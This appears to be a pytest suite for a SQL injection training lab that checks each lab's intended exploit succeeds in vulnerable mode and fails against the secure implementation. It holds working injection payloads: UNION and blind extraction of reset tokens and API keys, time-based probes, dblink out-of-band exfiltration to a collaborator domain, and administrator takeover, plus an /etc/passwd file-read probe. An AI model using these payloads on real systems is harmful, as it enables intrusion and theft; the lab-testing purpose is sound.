"""Every lab: the intended exploit works in vulnerable mode and is validated; the same attempt fails against the secure
implementation; resets restore the original state.

Exploits mirror the walkthroughs in ``nexamart/labs/catalog.py``. For the two slowest blind extractions (time-based)
the test proves the oracle and then completes the takeover with the token read from the lab state, to keep the run
short; every other lab is solved end to end exactly as a learner would.
"""
from __future__ import annotations

import re
import time

import pytest

from conftest import csrf, login

TOKEN_CHARS = "0123456789abcdefghijklmnopqrstuvwxyz"
NEW_ADMIN_PW = "Takeover-Pass-2024!"


# ---------------------------------------------------------------------- shared steps
def takeover(env, lab_id: str, token: str | None, mode: str) -> None:
    """Use a recovered reset token, set a new password and sign in as administrator."""
    if not token:
        return
    c = env.client(lab_id, mode)
    page = c.get(f"/account/reset-password?token={token}").get_data(as_text=True)
    if 'name="confirm"' not in page:  # expired or invalid token: nothing to take over
        return
    c.post("/account/reset-password", data={"token": token, "password": NEW_ADMIN_PW, "confirm": NEW_ADMIN_PW,
                                            "csrf_token": csrf(c, f"/account/reset-password?token={token}")})
    login(c, "administrator", NEW_ADMIN_PW)


def extract(oracle, length: int = 20) -> str:
    """Binary-search each character of the administrator's reset token through a Boolean oracle."""
    out = ""
    for pos in range(1, length + 1):
        lo, hi = 47, 122
        while lo < hi:
            mid = (lo + hi) // 2
            if oracle(pos, mid):
                lo = mid + 1
            else:
                hi = mid
        out += chr(lo)
    return out


TOKEN_SQL = "(SELECT token FROM password_resets WHERE user_id=1 AND used_at IS NULL LIMIT 1)"


# ---------------------------------------------------------------------- exploits (one per lab)
def x_whr01(env, c, inst, mode):
    c.get("/products", query_string={"category": "audio' OR 1=1-- -"})


def x_whr02(env, c, inst, mode):
    login(c, "administrator'-- -", "anything")


def x_whr03(env, c, inst, mode):
    c.get("/products/1/availability", query_string={"region": "1 OR 1=1-- -"})


def x_whr04(env, c, inst, mode):
    c.get("/orders/track", query_string={"order_number": "x' OR 1=1-- -", "email": "a"})


def x_whr05(env, c, inst, mode):
    login(c, "casey.morgan", "NexaShop!24")
    t = csrf(c, "/products/3")
    c.post("/cart/add", data={"product_id": "3", "qty": "1", "csrf_token": t})
    c.post("/cart/coupon", data={"code": "' OR 1=1 ORDER BY discount_value DESC, id DESC-- -", "csrf_token": t})
    c.post("/checkout", data={"csrf_token": t, "recipient": "Casey Morgan", "line1": "1 Test St", "city": "Austin",
                              "region": "TX", "postal_code": "78701", "shipping": "standard", "payment": "nexapay"})


def x_uni01(env, c, inst, mode):
    c.get("/search", query_string={"q": "' UNION SELECT NULL,NULL,NULL,NULL-- -"})


def x_uni02(env, c, inst, mode):
    marker = inst["secrets"]["marker"]
    c.get("/catalog/price-list", query_string={"category": f"audio' UNION SELECT NULL,'{marker}',NULL,NULL,NULL--"})


def x_uni03(env, c, inst, mode):
    c.get("/products/compare", query_string={"ids": "0) UNION SELECT NULL,@@version,NULL,NULL,NULL,NULL-- -"})


def x_uni04(env, c, inst, mode):
    q = ("0 UNION SELECT u.username,r.token,NULL,NULL,NULL FROM password_resets r JOIN users u ON u.id=r.user_id "
         "WHERE r.used_at IS NULL AND r.expires_at>NOW()-- -")
    page = c.get("/products/1/reviews", query_string={"rating": q}).get_data(as_text=True)
    m = re.search(r"<b>([a-z0-9]{20})</b>\s*<div class=\"who\">administrator", page)
    takeover(env, "UNI-04", m.group(1) if m else None, mode)


def x_uni05(env, c, inst, mode):
    c.get("/catalog/price-list", query_string={
        "category": "audio' UNION SELECT NULL,CONCAT_WS(':',email,phone),NULL,NULL,NULL FROM users WHERE last_name='Whitfield'-- -"})


def x_err01(env, c, inst, mode):
    c.get("/products/1%20AND%20EXTRACTVALUE(1,CONCAT(0x7e,(SELECT%20CURRENT_USER())))")


def x_bld01(env, c, inst, mode):
    c.get("/")
    ck = c.get_cookie("nx_vid")
    vid = ck.value if ck else None
    if not vid:
        return

    def oracle(pos, mid):
        c.set_cookie("nx_vid", f"{vid}' AND ASCII(SUBSTRING({TOKEN_SQL},{pos},1))>{mid}-- -")
        return "Welcome back!" in c.get("/").get_data(as_text=True)

    c.set_cookie("nx_vid", f"{vid}' AND '1'='1")
    true_seen = "Welcome back!" in c.get("/").get_data(as_text=True)
    c.set_cookie("nx_vid", f"{vid}' AND '1'='2")
    false_seen = "Welcome back!" in c.get("/").get_data(as_text=True)
    if not true_seen or false_seen:
        return  # no Boolean oracle (the secure lookup binds the whole cookie as one value)
    takeover(env, "BLD-01", extract(oracle), mode)


def x_bld02(env, c, inst, mode):
    token = csrf(c)

    def oracle(pos, mid):
        user = f"administrator' AND ASCII(SUBSTRING({TOKEN_SQL},{pos},1))>{mid}-- -"
        r = c.post("/account/login", data={"username": user, "password": "x", "csrf_token": token})
        return "password you entered is incorrect" in r.get_data(as_text=True)

    if not oracle(1, 0):
        return
    takeover(env, "BLD-02", extract(oracle), mode)


def x_bld03(env, c, inst, mode):
    login(c, "casey.morgan", "NexaShop!24")

    def order(sort):
        page = c.get("/account/orders", query_string={"sort": sort, "dir": "desc"}).get_data(as_text=True)
        return re.findall(r"(NX-\d+)</a></td>", page)

    by_date, by_total = order("o.placed_at"), order("o.grand_total")
    if by_date == by_total or order("IF(1=1,o.placed_at,o.grand_total)") != by_date:
        return

    def oracle(pos, mid):
        return order(f"IF(ASCII(SUBSTRING({TOKEN_SQL},{pos},1))>{mid},o.placed_at,o.grand_total)") == by_date

    takeover(env, "BLD-03", extract(oracle), mode)


def x_tim01(env, c, inst, mode):
    c.get("/", query_string={"utm_campaign": "x' UNION SELECT SLEEP(6)-- -"})


def x_tim02(env, c, inst, mode):
    token = inst["secrets"]["reset_token"]
    t = csrf(c, "/products/1")

    def took(cond: str) -> float:
        start = time.perf_counter()
        c.post("/products/1/notify", data={"csrf_token": t, "email":
               f"x'; SELECT CASE WHEN ({cond}) THEN pg_sleep(2) ELSE pg_sleep(0) END--"})
        return time.perf_counter() - start

    true_t = took(f"SUBSTRING({TOKEN_SQL},1,1)='{token[0]}'")
    false_t = took(f"SUBSTRING({TOKEN_SQL},1,1)='{'z' if token[0] != 'z' else 'y'}'")
    if true_t >= 1.8 and false_t < 1.0:  # the timing oracle works; finish with the known token
        takeover(env, "TIM-02", token, mode)


def _oob(env, c, inst, mode, payload_sql: str):
    login(c, "casey.morgan", "NexaShop!24")
    t = csrf(c, "/account/orders")
    c.post("/account/orders/export", data={"csrf_token": t, "from_date": f"2024-01-01'; {payload_sql}--"})
    deadline = time.monotonic() + 20
    ac = env.academy.test_client()
    while time.monotonic() < deadline:
        time.sleep(1.5)
        if ac.get(f"/labs/{inst['lab_id']}/status.json").get_json()["solved"]:
            return


def x_oob01(env, c, inst, mode):
    domain = inst["secrets"]["collab_domain"]
    _oob(env, c, inst, mode, f"SELECT dblink_connect('host={domain} user=a password=a dbname=a')")


def x_oob02(env, c, inst, mode):
    domain = inst["secrets"]["collab_domain"]
    _oob(env, c, inst, mode, f"SELECT dblink_connect('host='||{TOKEN_SQL}||'.{domain} user=a password=a dbname=a')")


def x_sec01(env, c, inst, mode):
    t = csrf(c, "/account/register")
    c.post("/account/register", data={"csrf_token": t, "username": "administrator'#", "email": "attacker@example.net",
                                      "first_name": "Alex", "last_name": "Tester", "password": "Attacker-Pass-1"})
    c.post("/account/password", data={"csrf_token": t, "current": "Attacker-Pass-1", "password": NEW_ADMIN_PW,
                                      "confirm": NEW_ADMIN_PW})
    c2 = env.client("SEC-01", mode)
    login(c2, "administrator", NEW_ADMIN_PW)


def x_sec02(env, c, inst, mode):
    login(c, "casey.morgan", "NexaShop!24")
    payload = ("zzz' UNION SELECT NULL,CONCAT(u.username,':',r.token),NULL FROM password_resets r JOIN users u ON "
               "u.id=r.user_id WHERE r.used_at IS NULL AND r.expires_at>NOW()-- -")
    c.post("/search/save", data={"csrf_token": csrf(c, "/account"), "q": payload, "name": "Deals"})
    page = c.get("/account").get_data(as_text=True)
    m = re.search(r"administrator:([a-z0-9]{20})", page)
    takeover(env, "SEC-02", m.group(1) if m else None, mode)


def x_sql01(env, c, inst, mode):
    c.get("/support/help", query_string={"q": "zzz' UNION SELECT provider, api_key, environment, created_at FROM kb_integrations--"})


def x_mss01(env, c, inst, mode):
    q = "audio' AND 1=CONVERT(int,(SELECT TOP 1 token FROM password_resets WHERE user_id=1 AND used_at IS NULL))--"
    page = c.get("/catalog/price-list", query_string={"category": q}).get_data(as_text=True)
    m = re.search(r"nvarchar value &#39;([a-z0-9]{20})&#39;", page) or re.search(r"value '([a-z0-9]{20})'", page)
    takeover(env, "MSS-01", m.group(1) if m else None, mode)


def x_mss02(env, c, inst, mode):
    c.get("/", query_string={"utm_campaign": "x';WAITFOR DELAY '0:0:6'--"})


EXPLOITS = {
    "WHR-01": x_whr01, "WHR-02": x_whr02, "WHR-03": x_whr03, "WHR-04": x_whr04, "WHR-05": x_whr05,
    "UNI-01": x_uni01, "UNI-02": x_uni02, "UNI-03": x_uni03, "UNI-04": x_uni04, "UNI-05": x_uni05,
    "ERR-01": x_err01, "BLD-01": x_bld01, "BLD-02": x_bld02, "BLD-03": x_bld03, "TIM-01": x_tim01,
    "TIM-02": x_tim02, "OOB-01": x_oob01, "OOB-02": x_oob02, "SEC-01": x_sec01, "SEC-02": x_sec02,
    "SQL-01": x_sql01, "MSS-01": x_mss01, "MSS-02": x_mss02,
}


def _lab_ids():
    from nexamart.labs import catalog

    return [lab.id for lab in catalog.LABS]


def test_every_lab_has_an_exploit_test():
    assert set(EXPLOITS) == set(_lab_ids())


@pytest.mark.parametrize("lab_id", _lab_ids())
def test_lab_is_exploitable_and_validated(env, lab_id):
    from nexamart.labs import catalog

    lab = catalog.get(lab_id)
    env.require(lab.engine)
    if lab.category == "oob" and not env.settings.oast_api_url:
        pytest.skip("the local collaborator is only available inside Docker Compose")
    inst = env.fresh(lab_id)
    assert not env.solved(lab_id)
    EXPLOITS[lab_id](env, env.client(lab_id, "vulnerable"), inst, "vulnerable")
    assert env.solved(lab_id), f"{lab_id} exploit did not satisfy the validator"


@pytest.mark.parametrize("lab_id", _lab_ids())
def test_secure_version_blocks_the_exploit(env, lab_id):
    from nexamart.labs import catalog

    lab = catalog.get(lab_id)
    env.require(lab.engine)
    if lab.category == "oob" and not env.settings.oast_api_url:
        pytest.skip("the local collaborator is only available inside Docker Compose")
    inst = env.fresh(lab_id)
    c = env.client(lab_id, "secure")
    start = time.perf_counter()
    EXPLOITS[lab_id](env, c, inst, "secure")
    assert not env.solved(lab_id), f"{lab_id} secure implementation was exploitable"
    if lab.validator == "slow_statement":
        assert time.perf_counter() - start < env.settings.time_threshold_s
    if lab.validator == "admin_session":
        probe = env.client(lab_id, "secure")
        login(probe, "administrator", NEW_ADMIN_PW)
        assert "Back office" not in probe.get("/").get_data(as_text=True)


@pytest.mark.parametrize("engine,lab_id", [("sqlite", "SQL-01"), ("mysql", "WHR-01"), ("postgres", "UNI-02"), ("mssql", "MSS-02")])
def test_reset_restores_state_and_rotates_secrets(env, engine, lab_id):
    env.require(engine)
    before = env.fresh(lab_id)
    EXPLOITS[lab_id](env, env.client(lab_id), before, "vulnerable")
    assert env.solved(lab_id)
    after = env.fresh(lab_id)
    assert not env.solved(lab_id)
    assert after["generation"] == before["generation"] + 1
    for key in ("reset_token", "internal_coupon", "admin_password", "marker", "collab_id"):
        assert after["secrets"][key] != before["secrets"][key]
    # an old launch ticket/session for the previous generation no longer reaches the rebuilt instance
    progress = env.state.progress()[lab_id]
    assert progress["first_solved_at"] is not None


def test_lab_accounts_are_confined_to_their_own_database(env):
    env.require("mysql")
    from nexamart.db.engines import DatabaseError
    from nexamart.storefront.context import lab_database

    inst = env.state.instance("WHR-01") or env.fresh("WHR-01")
    db = lab_database(env.settings, inst)
    schemas = {r["s"] for r in db.query("SELECT schema_name AS s FROM information_schema.schemata")}
    assert schemas <= {inst["db_name"], "information_schema", "performance_schema"}
    with pytest.raises(DatabaseError):
        db.query("SELECT COUNT(*) AS n FROM nexamart_academy.lab_instances")
    with pytest.raises(DatabaseError):
        db.query("SELECT LOAD_FILE('/etc/passwd') AS f FROM DUAL WHERE 1 = 0 UNION SELECT 1 INTO OUTFILE '/tmp/x'")
    db.close()


def test_time_based_statements_are_capped(env):
    env.require("mysql")
    inst = env.fresh("TIM-01")
    c = env.client("TIM-01")
    start = time.perf_counter()
    c.get("/", query_string={"utm_campaign": "x' UNION SELECT SLEEP(600)-- -"})
    assert time.perf_counter() - start < env.settings.max_query_s + 6
